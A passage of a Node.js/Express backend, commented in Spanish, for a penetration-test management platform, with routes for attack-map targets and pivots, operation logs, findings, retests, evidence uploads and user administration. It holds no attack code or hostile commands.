      created++;
    }
    res.json({ ok: true, created, updated });
  } catch(e) {
    console.error('scope/sync-from-phases error:', e);
    res.status(500).json({ error: 'Error al sincronizar scope desde fases' });
  }
});

// ── ATTACK MAP - TARGETS ──────────────────────────────────────────────────────
app.get("/api/engagements/:id/targets", auth(), async (req, res) => {
  res.json(await qRows("SELECT * FROM engagement_targets WHERE engagement_id=? ORDER BY created_at", [req.params.id]));
});

app.post("/api/engagements/:id/targets", auth(ESCRIBEN), async (req, res) => {
  const { ip_address, fqdn, url_address, os_type, notes, owned, jumped_from_id } = req.body;
  if (!ip_address && !fqdn && !url_address) return res.status(400).json({ error: "Se requiere ip_address, fqdn o url_address" });
  const tid = uuidv4();
  await qRun(
    "INSERT INTO engagement_targets (id,engagement_id,ip_address,fqdn,url_address,os_type,notes,owned,jumped_from_id) VALUES (?,?,?,?,?,?,?,?,?)",
    [tid, req.params.id, ip_address||null, fqdn||null, url_address||null, os_type||'other', notes||null, owned?1:0, jumped_from_id||null]
  );
  res.status(201).json(await qRow("SELECT * FROM engagement_targets WHERE id=?", [tid]));
});

app.put("/api/engagements/:id/targets/:tid", auth(ESCRIBEN), async (req, res) => {
  const { ip_address, fqdn, url_address, os_type, owned, jumped_from_id, notes } = req.body;
  await qRun(
    `UPDATE engagement_targets SET
      ip_address=COALESCE(?,ip_address), fqdn=COALESCE(?,fqdn), url_address=COALESCE(?,url_address),
      os_type=COALESCE(?,os_type), owned=COALESCE(?,owned), jumped_from_id=?,notes=COALESCE(?,notes)
     WHERE id=? AND engagement_id=?`,
    [ip_address??null, fqdn??null, url_address??null, os_type??null,
     owned!=null?owned:null, jumped_from_id??null, notes??null,
     req.params.tid, req.params.id]
  );
  res.json(await qRow("SELECT * FROM engagement_targets WHERE id=?", [req.params.tid]));
});

app.patch("/api/engagements/:id/targets/:tid/owned", auth(ESCRIBEN), async (req, res) => {
  const { owned } = req.body;
  await qRun("UPDATE engagement_targets SET owned=? WHERE id=? AND engagement_id=?",
    [owned?1:0, req.params.tid, req.params.id]);
  res.json({ ok: true, owned: !!owned });
});

app.patch("/api/engagements/:id/targets/:tid/position", auth(ESCRIBEN), async (req, res) => {
  const { x, y } = req.body;
  await qRun("UPDATE engagement_targets SET x_position=?, y_position=? WHERE id=? AND engagement_id=?",
    [x, y, req.params.tid, req.params.id]);
  res.json({ ok: true });
});

app.patch("/api/engagements/:id/targets/:tid/pivot", auth(ESCRIBEN), async (req, res) => {
  const { jumped_from_id } = req.body;
  await qRun("UPDATE engagement_targets SET jumped_from_id=? WHERE id=? AND engagement_id=?",
    [jumped_from_id || null, req.params.tid, req.params.id]);
  res.json({ ok: true });
});

app.delete("/api/engagements/:id/targets/:tid", auth(ESCRIBEN), async (req, res) => {
  await qRun("DELETE FROM engagement_targets WHERE id=? AND engagement_id=?", [req.params.tid, req.params.id]);
  res.json({ ok: true });
});

// Importar scope items como targets del Attack Map
app.post("/api/engagements/:id/targets/import-scope", auth(ESCRIBEN), async (req, res) => {
  const eid = req.params.id;
  const scopeItems = await qRows(
    "SELECT * FROM scope_items WHERE engagement_id=? AND in_scope=1",
    [eid]
  );
  if (!scopeItems.length) return res.json({ imported: 0, skipped: 0 });

  function parseUrl(val) {
    try {
      const u = new URL(val);
      return {
        host: u.hostname,
        port: u.port ? parseInt(u.port) : (u.protocol === 'https:' ? 443 : 80),
        proto: 'tcp',
      };
    } catch(_) { return null; }
  }

  const existing = await qRows("SELECT id,ip_address,fqdn,url_address FROM engagement_targets WHERE engagement_id=?", [eid]);
  const processedTargets = new Map();
  for (const t of existing) {
    if (t.ip_address)  processedTargets.set(t.ip_address,  { id: t.id });
    if (t.fqdn)        processedTargets.set(t.fqdn,        { id: t.id });
    if (t.url_address) processedTargets.set(t.url_address, { id: t.id });
  }

  const addPort = async (targetId, port, proto, service) => {
    try {
      await qRun(
        "INSERT IGNORE INTO target_ports (id,target_id,engagement_id,port_number,protocol,service_name) VALUES (?,?,?,?,?,?)",
        [uuidv4(), targetId, eid, port, proto || 'tcp', service || null]
      );
    } catch(_) {}
  };

  const TYPE_ORDER = { ip: 0, cidr: 1, domain: 2, url: 3, application: 4, other: 5 };
  scopeItems.sort((a, b) => (TYPE_ORDER[a.type] ?? 5) - (TYPE_ORDER[b.type] ?? 5));

  let imported = 0, skipped = 0;
  for (const s of scopeItems) {
    const val = s.value?.trim();
    if (!val) { skipped++; continue; }

    const isIp  = /^\d{1,3}(\.\d{1,3}){3}(\/\d+)?$/.test(val);
    const isUrl = /^https?:\/\//.test(val);

    let urlParsed = null;
    if (isUrl) {
      urlParsed = parseUrl(val);
      if (urlParsed) {
        const overlapping = processedTargets.get(urlParsed.host);
        if (overlapping) {
          await addPort(overlapping.id, urlParsed.port, urlParsed.proto, null);
          skipped++;
          continue;
        }
      }
    }

    if (processedTargets.has(val)) {
      const existingId = processedTargets.get(val).id;
      if (s.os_type && s.os_type !== 'other') {
        await qRun(
          "UPDATE engagement_targets SET os_type=? WHERE id=? AND (os_type IS NULL OR os_type='other')",
          [s.os_type, existingId]
        );
      }
      if (s.pwned) {
        await qRun("UPDATE engagement_targets SET owned=1 WHERE id=?", [existingId]);
      }
      const scopePorts = s.ports ? (typeof s.ports === 'string' ? JSON.parse(s.ports) : s.ports) : [];
      for (const p of scopePorts) {
        if (!p.port) continue;
        await addPort(existingId, p.port, p.proto || 'tcp', p.service || null);
      }
      skipped++;
      continue;
    }

    const ip_address  = isIp  ? val : null;
    const url_address = isUrl ? val : null;
    const fqdn        = (!isIp && !isUrl) ? val : null;

    let os_type = s.os_type || 'other';
    if (!s.os_type) {
      if (s.type === 'network') os_type = 'router';
      else if (s.type === 'url' || isUrl) os_type = 'server';
    }

    const owned = s.pwned ? 1 : 0;
    const tid   = uuidv4();
    await qRun(
      "INSERT INTO engagement_targets (id,engagement_id,ip_address,fqdn,url_address,os_type,owned,notes) VALUES (?,?,?,?,?,?,?,?)",
      [tid, eid, ip_address, fqdn, url_address, os_type, owned, s.notes||null]
    );

    const ports = s.ports ? (typeof s.ports === 'string' ? JSON.parse(s.ports) : s.ports) : [];
    for (const p of ports) {
      if (!p.port) continue;
      await addPort(tid, p.port, p.proto || 'tcp', p.service || null);
    }

    processedTargets.set(val, { id: tid });
    if (ip_address)  processedTargets.set(ip_address,  { id: tid });
    if (fqdn)        processedTargets.set(fqdn,         { id: tid });
    if (url_address) processedTargets.set(url_address,  { id: tid });
    if (urlParsed?.host) processedTargets.set(urlParsed.host, { id: tid });

    imported++;
  }
  res.json({ imported, skipped });
});

// ── Sync Attack Map from engagement phase logs ────────────────────────────────
app.post("/api/engagements/:id/attack-map/sync-from-phases", auth(ESCRIBEN), async (req, res) => {
  const eid = req.params.id;
  try {
    const [scanLogs, exploitLogs, postExploitLogs, targets, scopeItems] = await Promise.all([
      qRows("SELECT target, command, notes FROM operation_logs WHERE engagement_id=? AND phase_type IN ('scanning','recon')", [eid]),
      qRows("SELECT target FROM operation_logs WHERE engagement_id=? AND phase_type='exploitation' AND (outcome='success' OR (outcome IS NULL AND target IS NOT NULL))", [eid]),
      qRows("SELECT target FROM operation_logs WHERE engagement_id=? AND phase_type='post_exploitation'", [eid]),
      qRows("SELECT id, ip_address, fqdn, url_address, owned, jumped_from_id, os_type, notes FROM engagement_targets WHERE engagement_id=?", [eid]),
      qRows("SELECT id, value, ports, pwned, os_type, notes FROM scope_items WHERE engagement_id=?", [eid]),
    ]);

    const targetByValue = new Map();
    for (const t of targets) {
      if (t.ip_address)  targetByValue.set(t.ip_address,  t);
      if (t.fqdn)        targetByValue.set(t.fqdn,        t);
      if (t.url_address) targetByValue.set(t.url_address, t);
    }
    const scopeByValue = new Map();
    for (const s of scopeItems) {
      scopeByValue.set(s.value, s);
      const norm = normalizeTarget(s.value);
      if (norm && norm !== s.value) scopeByValue.set(norm, s);
    }

    const singleTarget = targets.length === 1 ? (targets[0].ip_address || targets[0].fqdn || targets[0].url_address) : null;
    const portsByTarget = new Map();
    for (const log of scanLogs) {
      const t = normalizeTarget(log.target) || singleTarget;
      if (!t) continue;
      const parsed = parseScanCommand(log.command);
      if (parsed?.port) {
        if (!portsByTarget.has(t)) portsByTarget.set(t, []);
        portsByTarget.get(t).push({
          port:    parsed.port,
          proto:   'tcp',
          service: [parsed.service, parsed.version].filter(Boolean).join(' ') || null,
        });
      }
      const notePorts = parsePortsFromNotes(log.notes);
      for (const p of notePorts) {
        if (!portsByTarget.has(t)) portsByTarget.set(t, []);
        const existing = portsByTarget.get(t);
        if (!existing.find(ep => ep.port === p.port)) existing.push(p);
      }
    }

    let portsAdded = 0, ownedUpdated = 0;

    for (const [targetVal, ports] of portsByTarget) {
      const engTarget = targetByValue.get(targetVal);
      if (engTarget) {
        for (const p of ports) {
          try {
            const inserted = await qRun(
              `INSERT IGNORE INTO target_ports
               (id, target_id, engagement_id, port_number, protocol, service_name)
               VALUES (?, ?, ?, ?, ?, ?)`,
              [uuidv4(), engTarget.id, eid, p.port, p.proto, p.service]
            );
            if (inserted.affectedRows > 0) portsAdded++;
            else if (p.service) {
              await qRun(
                `UPDATE target_ports SET service_name=? WHERE target_id=? AND port_number=? AND protocol=?`,
                [p.service, engTarget.id, p.port, p.proto]
              );
            }
          } catch(_) {}
        }
      }

      const scopeItem = scopeByValue.get(targetVal);
      if (scopeItem) {
        const existing = scopeItem.ports
          ? (typeof scopeItem.ports === 'string' ? JSON.parse(scopeItem.ports) : scopeItem.ports)
          : [];
        const merged = [...existing];
        let changed = false;
        for (const p of ports) {
          if (!merged.find(ep => ep.port === p.port)) {
            merged.push({ port: p.port, proto: p.proto, service: p.service });
            changed = true;
          }
        }
        if (changed) await qRun("UPDATE scope_items SET ports=? WHERE id=?", [JSON.stringify(merged), scopeItem.id]);
      }
    }

    const ownedVals = new Set(exploitLogs.map(l => normalizeTarget(l.target)).filter(Boolean));
    for (const targetVal of ownedVals) {
      const engTarget = targetByValue.get(targetVal);
      if (engTarget && !engTarget.owned) {
        await qRun("UPDATE engagement_targets SET owned=1 WHERE id=?", [engTarget.id]);
        engTarget.owned = 1;
        ownedUpdated++;
      }
      const scopeItem = scopeByValue.get(targetVal);
      if (scopeItem && !scopeItem.pwned) {
        await qRun("UPDATE scope_items SET pwned=1 WHERE id=?", [scopeItem.id]);
      }
    }

    let edgesAdded = 0;
    for (const log of postExploitLogs) {
      if (!log.target || !log.target.includes(' → ')) continue;
      const parts    = log.target.split(' → ');
      const fromVal  = normalizeTarget(parts[0].trim());
      const toVal    = normalizeTarget(parts[parts.length - 1].trim());
      const fromNode = targetByValue.get(fromVal);
      const toNode   = targetByValue.get(toVal);
      if (!fromNode || !toNode || fromNode.id === toNode.id) continue;
      if (!toNode.jumped_from_id) {
        await qRun("UPDATE engagement_targets SET jumped_from_id=? WHERE id=?", [fromNode.id, toNode.id]);
        toNode.jumped_from_id = fromNode.id;
        edgesAdded++;
      }
    }

    let attackerNode = targets.find(t => t.os_type === 'kali')
      || targets.find(t => t.os_type === 'parrot')
      || targets.find(t => t.os_type === 'linux');

    if (attackerNode) {
      for (const log of exploitLogs) {
        const targetVal = normalizeTarget(log.target);
        if (!targetVal) continue;
        const victim = targetByValue.get(targetVal);
        if (!victim || victim.id === attackerNode.id) continue;
        if (!victim.jumped_from_id) {
          await qRun("UPDATE engagement_targets SET jumped_from_id=? WHERE id=?", [attackerNode.id, victim.id]);
          victim.jumped_from_id = attackerNode.id;
          edgesAdded++;
        }
      }
    }

    // Sync scope_items.ports → target_ports
    for (const engTarget of targets) {
      const val = engTarget.ip_address || engTarget.fqdn || engTarget.url_address;
      if (!val) continue;
      const scopeItem = scopeByValue.get(val);
      if (!scopeItem?.ports) continue;
      const scopePorts = typeof scopeItem.ports === 'string' ? JSON.parse(scopeItem.ports) : scopeItem.ports;
      for (const p of scopePorts) {
        if (!p.port) continue;
        try {
          const inserted = await qRun(
            "INSERT IGNORE INTO target_ports (id,target_id,engagement_id,port_number,protocol,service_name) VALUES (?,?,?,?,?,?)",
            [uuidv4(), engTarget.id, eid, p.port, p.proto || 'tcp', p.service || null]
          );
          if (inserted.affectedRows > 0) portsAdded++;
        } catch(_) {}
      }
    }

    // Sync os_type: scope_items → engagement_targets
    const VALID_OS = new Set([
      'windows','windowsserver','linux','ubuntu','debian','kali','parrot','arch',
      'fedora','redhat','macos','router','server','firewall','switch',
      'printer','nas','iot','camera','android','ios','freebsd','other',
    ]);
    const OS_FALLBACK = { opensuse: 'linux', mint: 'linux' };
    let osUpdated = 0;
    for (const engTarget of targets) {
      if (engTarget.os_type && engTarget.os_type !== 'other') continue;
      const val = engTarget.ip_address || engTarget.fqdn || engTarget.url_address;
      const scopeItem = val ? scopeByValue.get(val) : null;
      let candidate = scopeItem?.os_type || null;
      if (!candidate || candidate === 'other') candidate = inferOsFromText(engTarget.notes);
      if ((!candidate || candidate === 'other') && scopeItem?.notes) candidate = inferOsFromText(scopeItem.notes);
      if (!candidate || candidate === 'other') continue;
      const mappedOs = VALID_OS.has(candidate) ? candidate : (OS_FALLBACK[candidate] ?? 'other');
      if (mappedOs === 'other') continue;
      try {
        await qRun("UPDATE engagement_targets SET os_type=? WHERE id=?", [mappedOs, engTarget.id]);
        engTarget.os_type = mappedOs;
        osUpdated++;
      } catch(_) {}
    }

    res.json({ ok: true, portsAdded, ownedUpdated, edgesAdded, osUpdated });
  } catch (e) {
    console.error('sync-from-phases error:', e);
    res.status(500).json({ error: 'Error al sincronizar desde fases' });
  }
});

// Attack Map data - nodos y edges para vis-network
app.get("/api/engagements/:id/attack-map", auth(), async (req, res) => {
  const targets = await qRows("SELECT * FROM engagement_targets WHERE engagement_id=? ORDER BY created_at", [req.params.id]);
  const tids = targets.map(t => t.id);
  let portsByTarget = {};
  if (tids.length) {
    const placeholders = tids.map(() => '?').join(',');
    const ports = await qRows(
      `SELECT target_id, port_number, protocol, service_name, product, version
       FROM target_ports WHERE target_id IN (${placeholders}) AND state='open' ORDER BY port_number`,
      tids
    );
    ports.forEach(p => {
      if (!portsByTarget[p.target_id]) portsByTarget[p.target_id] = [];
      portsByTarget[p.target_id].push({
        port: p.port_number, proto: p.protocol,
        service: [p.service_name, p.product, p.version].filter(Boolean).join(' '),
      });
    });
  }
  const nodes = targets.map(t => ({
    id:     t.id,
    label:  t.ip_address || t.fqdn || t.url_address || 'host',
    ip:     t.ip_address,
    fqdn:   t.fqdn,
    url:    t.url_address,
    type:   t.os_type,
    owned:  !!t.owned,
    notes:  t.notes,
    x:      t.x_position,
    y:      t.y_position,
    ports:  portsByTarget[t.id] || [],
  }));
  const edges = targets
    .filter(t => t.jumped_from_id)
    .map(t => ({ from: t.jumped_from_id, to: t.id }));
  res.json({ nodes, edges });
});

// Puertos de un target específico
app.get("/api/engagements/:id/targets/:tid/ports", auth(), async (req, res) => {
  const ports = await qRows(
    "SELECT * FROM target_ports WHERE target_id=? AND engagement_id=? ORDER BY port_number",
    [req.params.tid, req.params.id]
  );
  res.json(ports);
});

// ── OPERATION LOGS ────────────────────────────────────────────────────────────
app.get("/api/engagements/:id/phases/:phase/logs", auth(), async (req, res) => {
  const logs = await qRows(
    "SELECT * FROM operation_logs WHERE engagement_id=? AND phase_type=? ORDER BY logged_at DESC",
    [req.params.id, req.params.phase]
  );
  res.json(logs);
});

app.post("/api/engagements/:id/phases/:phase/logs", auth(ESCRIBEN), async (req, res) => {
  const { target, tool, command, notes } = req.body;
  if (!command && !notes) return res.status(400).json({ error: "command o notes requerido" });
  const lid = uuidv4();
  await qRun(
    "INSERT INTO operation_logs (id,engagement_id,phase_type,target,tool,command,notes,created_by) VALUES (?,?,?,?,?,?,?,?)",
    [lid, req.params.id, req.params.phase, target||null, tool||null, command||null, notes||null, req.user.id]
  );
  // Actualizar conteos en la fase
  await qRun(
    "UPDATE phases SET status='in_progress', started_at=COALESCE(started_at,NOW()) WHERE engagement_id=? AND phase_type=?",
    [req.params.id, req.params.phase]
  );
  res.status(201).json(await qRow("SELECT * FROM operation_logs WHERE id=?", [lid]));
});

app.delete("/api/engagements/:id/phases/:phase/logs/:lid", auth(ESCRIBEN), async (req, res) => {
  await qRun("DELETE FROM operation_logs WHERE id=? AND engagement_id=?", [req.params.lid, req.params.id]);
  res.json({ ok: true });
});

// ── FINDINGS ──────────────────────────────────────────────────────────────────
app.get("/api/engagements/:id/findings", auth(), async (req, res) => {
  const { phase } = req.query;
  let sql = "SELECT id,title,severity,status,cvss_score_31,affected_asset,phase_type,created_at FROM findings WHERE engagement_id=?";
  const params = [req.params.id];
  if (phase && phase !== 'all') { sql += " AND phase_type=?"; params.push(phase); }
  sql += " ORDER BY FIELD(severity,'critical','high','medium','low','info'), title";
  res.json(await qRows(sql, params));
});

app.get("/api/engagements/:id/findings/:fid", auth(), async (req, res) => {
  const f = await qRow("SELECT * FROM findings WHERE id=? AND engagement_id=?", [req.params.fid, req.params.id]);
  if (!f) return res.status(404).json({ error: "No encontrado" });
  f.evidences = await qRows("SELECT * FROM evidences WHERE finding_id=?", [req.params.fid]);
  res.json(f);
});

app.post("/api/engagements/:id/findings", auth(ESCRIBEN), async (req, res) => {
  const {
    title, description, steps_to_reproduce, affected_asset,
    cvss_vector_31, cvss_score_31, cvss_vector_40, cvss_score_40,
    severity, business_risk, exploitability,
    cwe_id, cwe_name, owasp_category, owasp_year,
    mitre_tactic, mitre_technique_id, mitre_technique_name,
    recommendation, executive_summary, references_list,
    phase_type, status,
  } = req.body;
  if (!title) return res.status(400).json({ error: "title es requerido" });
  const fid = uuidv4();
  await qRun(
    `INSERT INTO findings (id,engagement_id,phase_type,title,description,steps_to_reproduce,
      affected_asset,cvss_vector_31,cvss_score_31,cvss_vector_40,cvss_score_40,
      severity,initial_severity,business_risk,exploitability,cwe_id,cwe_name,owasp_category,owasp_year,
      mitre_tactic,mitre_technique_id,mitre_technique_name,
      recommendation,executive_summary,references_list,status,created_by)
     VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)`,
    [fid, req.params.id, phase_type||null, title, description||null, steps_to_reproduce||null,
     affected_asset||null, cvss_vector_31||null, cvss_score_31||null, cvss_vector_40||null, cvss_score_40||null,
     severity||'medium', severity||'medium', business_risk||'medium', exploitability||'theoretical',
     cwe_id||null, cwe_name||null, owasp_category||null, owasp_year||null,
     mitre_tactic||null, mitre_technique_id||null, mitre_technique_name||null,
     recommendation||null, executive_summary||null,
     references_list?JSON.stringify(references_list):null,
     status||'open', req.user.id]
  );
  const creado = await qRow("SELECT * FROM findings WHERE id=?", [fid]);
  // Aviso best-effort (correo/webhook) para hallazgos de severidad relevante. No corta el alta.
  try {
    const eng = await qRow("SELECT name FROM engagements WHERE id=?", [req.params.id]).catch(() => null);
    notificarHallazgo(creado, eng).catch(() => {});
  } catch { /* un aviso perdido no rompe la carga */ }
  res.status(201).json(creado);
});

app.put("/api/engagements/:id/findings/:fid", auth(ESCRIBEN), async (req, res) => {
  const f = await qRow("SELECT * FROM findings WHERE id=? AND engagement_id=?", [req.params.fid, req.params.id]);
  if (!f) return res.status(404).json({ error: "No encontrado" });
  const b = req.body;
  const v = (key, fallback = null) => b[key] !== undefined ? b[key] : (f[key] !== undefined ? f[key] : fallback);
  const vn = (key) => b[key] !== undefined ? (b[key] || null) : (f[key] || null);
  await qRun(
    `UPDATE findings SET title=?,description=?,steps_to_reproduce=?,affected_asset=?,
      cvss_vector_31=?,cvss_score_31=?,cvss_vector_40=?,cvss_score_40=?,
      severity=?,business_risk=?,exploitability=?,cwe_id=?,cwe_name=?,
      owasp_category=?,owasp_year=?,mitre_tactic=?,mitre_technique_id=?,mitre_technique_name=?,
      recommendation=?,executive_summary=?,references_list=?,phase_type=?,status=?,
      remediation_due_date=?
     WHERE id=?`,
    [v('title'), vn('description'), vn('steps_to_reproduce'), vn('affected_asset'),
     vn('cvss_vector_31'), vn('cvss_score_31'), vn('cvss_vector_40'), vn('cvss_score_40'),
     v('severity','medium'), v('business_risk','medium'), v('exploitability','theoretical'),
     vn('cwe_id'), vn('cwe_name'), vn('owasp_category'), vn('owasp_year'),
     vn('mitre_tactic'), vn('mitre_technique_id'), vn('mitre_technique_name'),
     vn('recommendation'), vn('executive_summary'),
     b.references_list !== undefined ? (b.references_list ? JSON.stringify(b.references_list) : null) : f.references_list,
     vn('phase_type'), v('status','open'), vn('remediation_due_date'), req.params.fid]
  );
  res.json(await qRow("SELECT * FROM findings WHERE id=?", [req.params.fid]));
});

// ── Reprueba (retest) + aceptación de riesgo + resumen de remediación ──────────
app.post("/api/engagements/:id/findings/:fid/retest", auth(ESCRIBEN), async (req, res) => {
  const f = await qRow("SELECT * FROM findings WHERE id=? AND engagement_id=?", [req.params.fid, req.params.id]);
  if (!f) return res.status(404).json({ error: "No encontrado" });
  const { result, retest_severity, notes } = req.body || {};
  if (!["passed","failed","partial"].includes(result))
    return res.status(400).json({ error: "result debe ser passed, failed o partial" });
  const nuevoStatus = result === "passed" ? "fixed" : result === "failed" ? "open" : "in_remediation";
  const sevValida = ["critical","high","medium","low","info"];
  const sevRetest = result === "passed" ? "info"
    : (retest_severity && sevValida.includes(retest_severity) ? retest_severity : f.severity);
  await qRun(
    `UPDATE findings SET retest_status=?, retest_severity=?, retest_notes=?,
      retested_at=NOW(), retested_by=?, status=? WHERE id=?`,
    [result, sevRetest, notes || null, req.user.id, nuevoStatus, req.params.fid]
  );
  auditLog(req.user.id, req.user.username, "finding_retest", "engagements", req.params.id, `${String(f.title).slice(0,60)} → ${result}`, req.ip);
  // Si el hallazgo nació de una vulnerabilidad continua, el retest queda en su historial (no la cierra).
  await require("./vulnerabilidades-engagement").registrarRetest({ qRows, qRun }, req.params.fid, result, req.user.username);
  res.json(await qRow("SELECT * FROM findings WHERE id=?", [req.params.fid]));
});

app.post("/api/engagements/:id/findings/:fid/accept-risk", auth(ESCRIBEN), async (req, res) => {
  const f = await qRow("SELECT * FROM findings WHERE id=? AND engagement_id=?", [req.params.fid, req.params.id]);
  if (!f) return res.status(404).json({ error: "No encontrado" });
  const motivo = (req.body && req.body.reason || "").trim();
  if (!motivo) return res.status(400).json({ error: "El motivo de la aceptación de riesgo es requerido" });
  await qRun(
    `UPDATE findings SET status='accepted', risk_accepted_reason=?, risk_accepted_by=?, risk_accepted_at=NOW() WHERE id=?`,
    [motivo, req.user.id, req.params.fid]
  );
  auditLog(req.user.id, req.user.username, "finding_risk_accepted", "engagements", req.params.id, String(f.title).slice(0,80), req.ip);
  res.json(await qRow("SELECT * FROM findings WHERE id=?", [req.params.fid]));
});

app.get("/api/engagements/:id/remediation-summary", auth(), async (req, res) => {
  const rows = await qRows(
    `SELECT id,title,severity,initial_severity,retest_status,retest_severity,
      status,remediation_due_date,retested_at,risk_accepted_at
     FROM findings WHERE engagement_id=?`,
    [req.params.id]
  );
  const hoy = new Date(); hoy.setHours(0,0,0,0);
  const resumen = {
    total: rows.length,
    por_retest: { not_retested: 0, passed: 0, failed: 0, partial: 0 },
    por_status: { open: 0, in_remediation: 0, fixed: 0, accepted: 0 },
    vencidos: 0,
    diffs: [],
  };
  for (const r of rows) {
    resumen.por_retest[r.retest_status] = (resumen.por_retest[r.retest_status] || 0) + 1;
    resumen.por_status[r.status] = (resumen.por_status[r.status] || 0) + 1;
    if (r.remediation_due_date && new Date(r.remediation_due_date) < hoy
        && !["fixed","accepted"].includes(r.status)) resumen.vencidos++;
    if (r.retest_status !== "not_retested" && r.initial_severity && r.initial_severity !== (r.retest_severity || r.severity)) {
      resumen.diffs.push({ id: r.id, title: r.title, de: r.initial_severity, a: r.retest_severity || r.severity });
    }
  }
  res.json(resumen);
});

app.delete("/api/engagements/:id/findings/:fid", auth(["admin","auditor"]), async (req, res) => {
  await qRun("DELETE FROM findings WHERE id=? AND engagement_id=?", [req.params.fid, req.params.id]);
  res.json({ ok: true });
});

// ── EVIDENCIAS ───────────────────────────────────────────────────────────────
app.get("/api/engagements/:id/evidences", auth(), async (req, res) => {
  const { finding_id, phase } = req.query;
  let sql = "SELECT * FROM evidences WHERE engagement_id=?";
  const params = [req.params.id];
  if (finding_id) { sql += " AND finding_id=?"; params.push(finding_id); }
  if (phase)      { sql += " AND phase_type=?";  params.push(phase); }
  sql += " ORDER BY uploaded_at DESC";
  res.json(await qRows(sql, params));
});

// Allowed MIME types for evidence uploads
const EVIDENCE_ALLOWED_MIMES = new Set([
  "image/png","image/jpeg","image/gif","image/webp","image/svg+xml","image/bmp",
  "application/pdf",
  "text/plain","text/csv","text/html","text/xml","application/xml",
  "application/json",
  "application/zip","application/x-zip-compressed",
  "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
  "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
  "application/vnd.ms-excel","application/msword",
  "video/mp4","video/webm",
]);
const EVIDENCE_ALLOWED_EXTS = new Set([
  ".png",".jpg",".jpeg",".gif",".webp",".svg",".bmp",
  ".pdf",".txt",".csv",".html",".xml",".json",".zip",
  ".docx",".doc",".xlsx",".xls",
  ".mp4",".webm",
]);

app.post("/api/engagements/:id/evidences", auth(ESCRIBEN), upload.single("file"), async (req, res) => {
  if (!req.file) return res.status(400).json({ error: "No se recibió archivo" });
  // Validate file type to prevent executable/script uploads
  const ext = path.extname(req.file.originalname).toLowerCase();
  if (!EVIDENCE_ALLOWED_MIMES.has(req.file.mimetype) || !EVIDENCE_ALLOWED_EXTS.has(ext)) {
    try { fs.unlinkSync(req.file.path); } catch {}
    return res.status(400).json({ error: "Tipo de archivo no permitido" });
  }
  const eng = await qRow("SELECT id FROM engagements WHERE id=?", [req.params.id]);
  if (!eng) return res.status(404).json({ error: "Engagement no encontrado" });
  const { finding_id, phase_type, caption } = req.body;
  const eid = uuidv4();
  await qRun(
    "INSERT INTO evidences (id,engagement_id,finding_id,phase_type,filename,original_name,file_type,file_size,caption,uploaded_by) VALUES (?,?,?,?,?,?,?,?,?,?)",
    [eid, req.params.id, finding_id||null, phase_type||null, req.file.filename,
     req.file.originalname, req.file.mimetype, req.file.size, caption||null, req.user.id]
  );
  res.status(201).json(await qRow("SELECT * FROM evidences WHERE id=?", [eid]));
});

app.delete("/api/engagements/:id/evidences/:eid", auth(ESCRIBEN), async (req, res) => {
  const ev = await qRow("SELECT filename FROM evidences WHERE id=? AND engagement_id=?", [req.params.eid, req.params.id]);
  if (!ev) return res.status(404).json({ error: "No encontrado" });
  try { fs.unlinkSync(path.join(UPLOADS_DIR, ev.filename)); } catch {}
  await qRun("DELETE FROM evidences WHERE id=?", [req.params.eid]);
  res.json({ ok: true });
});

// Servir archivos de evidencia.
// 🔴 U-05: aceptaba el JWT por ?token=, y la URL con la sesión quedaba en el historial, en los
// registros del proxy y en lo que se copiaba o compartía. Ahora solo con el header Authorization
// (auth(), igual que el resto de la API); el panel los baja con fetch y los muestra como blob.
app.get("/api/uploads/:filename", auth(), async (req, res) => {
  // Solo nombres generados por el servidor (hex de 32 de multer o UUID): evita path traversal.
  if (!/^(?:[0-9a-f]{32}|[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})$/.test(req.params.filename)) {
    return res.status(400).json({ error: "Nombre de archivo inválido" });
  }
  const filepath = path.join(UPLOADS_DIR, req.params.filename);
  if (!fs.existsSync(filepath)) return res.status(404).json({ error: "Archivo no encontrado" });
  res.sendFile(filepath);
});

// ── USUARIOS ──────────────────────────────────────────────────────────────────
app.get("/api/usuarios", auth(["admin"]), async (req, res) => {
  res.json(await qRows("SELECT id,username,email,full_name,role,is_active,last_login,created_at FROM users ORDER BY full_name"));
});

app.post("/api/usuarios", auth(["admin"]), async (req, res) => {
  const { username, email, full_name, password, role } = req.body;
  if (!username || !email || !password) return res.status(400).json({ error: "Faltan campos" });
  const err = validatePassword(password);
  if (err) return res.status(400).json({ error: err });
  const hash = await bcrypt.hash(password, 12);
  const id = uuidv4();
  try {
    await qRun("INSERT INTO users (id,username,email,full_name,password_hash,role) VALUES (?,?,?,?,?,?)",
      [id, username, email, full_name||'', hash, role||'pentester']);
    auditLog(req.user.id, req.user.username, "create_user", "users", id, `usuario: ${username}`, req.ip);
    res.status(201).json(await qRow("SELECT id,username,email,full_name,role,is_active FROM users WHERE id=?", [id]));
  } catch (e) {
    if (e.code === 'ER_DUP_ENTRY') return res.status(409).json({ error: "Usuario o email ya existe" });
    throw e;
  }
});

app.put("/api/usuarios/:id", auth(["admin"]), async (req, res) => {
  const u = await qRow("SELECT id FROM users WHERE id=?", [req.params.id]);
  if (!u) return res.status(404).json({ error: "No encontrado" });
  const { full_name, email, role, password } = req.body;
  if (password) {
    const err = validatePassword(password);
    if (err) return res.status(400).json({ error: err });
    const hash = await bcrypt.hash(password, 12);
    await qRun("UPDATE users SET full_name=?,email=?,role=?,password_hash=?,token_version=token_version+1 WHERE id=?",
      [full_name, email, role, hash, req.params.id]);
  } else {
    await qRun("UPDATE users SET full_name=?,email=?,role=? WHERE id=?", [full_name, email, role, req.params.id]);
  }
  const updated = await qRow("SELECT id,username,email,full_name,role,is_active,totp_enabled FROM users WHERE id=?", [req.params.id]);
  auditLog(req.user.id, req.user.username, "update_user", "users", req.params.id, `Usuario ${updated.username} actualizado`, req.ip);
  res.json(updated);
});

app.delete("/api/usuarios/:id", auth(["admin"]), async (req, res) => {
  if (req.params.id === req.user.id) return res.status(400).json({ error: "No podés eliminarte a vos mismo" });
  const u = await qRow("SELECT id FROM users WHERE id=?", [req.params.id]);
  if (!u) return res.status(404).json({ error: "No encontrado" });
  const del = await qRow("SELECT username FROM users WHERE id=?", [req.params.id]);
  await qRun("DELETE FROM users WHERE id=?", [req.params.id]);
  auditLog(req.user.id, req.user.username, "delete_user", "users", req.params.id, `usuario: ${del?.username}`, req.ip);
